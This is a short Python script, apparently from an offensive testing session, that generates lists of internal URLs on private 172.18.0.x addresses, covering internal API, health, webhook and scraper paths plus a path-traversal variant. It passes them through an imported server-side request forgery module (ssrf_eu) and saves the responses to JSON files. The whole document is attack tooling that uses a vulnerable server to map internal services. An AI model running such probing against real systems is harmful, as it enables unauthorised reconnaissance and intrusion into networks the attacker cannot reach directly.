import sys,json
sys.path.insert(0,'/root/i85414')
import ssrf_eu as S
stage=sys.argv[1]
paths=["/api/v1/ping","/api/v1/ping/","/API/v1/ping","/api/ping","/v1/ping","/api/v1/health","/api/v1/version","/api/v1/status",
 "/api/v1/notify","/api/v1/notification","/api/v1/messages","/api/v1/logs","/api/v1/scrape","/api/v1/crawl",
 "/m1/x","/m2/x","/m1/test-1.0-svc/x","/ws","/send-message","/internal/ping","/api/v1/configs/client","/api/v1/user",
 "/api/v1/internal/ping","/api/v1/internal/health","/api/v1/hooks","/api/v1/webhook","/webhook","/notify","/scraper"]
if stage=="p45":
    t={}; i=0
    for ip in ["172.18.0.4","172.18.0.5"]:
        for p in paths:
            i+=1; t["q%03d"%i]="http://%s%s"%(ip,p)
    out=S.run(t,5)
elif stage=="pingvar":
    t={}; i=0
    for ip in ["172.18.0.4","172.18.0.5","172.18.0.3"]:
        for p in ["/api/v1/ping","/api/v1/ping?x=1","/api/v1/ping/abc","/api/v1/ping/..%2fping"]:
            i+=1; t["v%03d"%i]="http://%s%s"%(ip,p)
    out=S.run(t,4)
json.dump(out,open("/root/i85414/ssrf_s5_%s.json"%stage,"w"),indent=1); print("SAVED",stage,len(out))
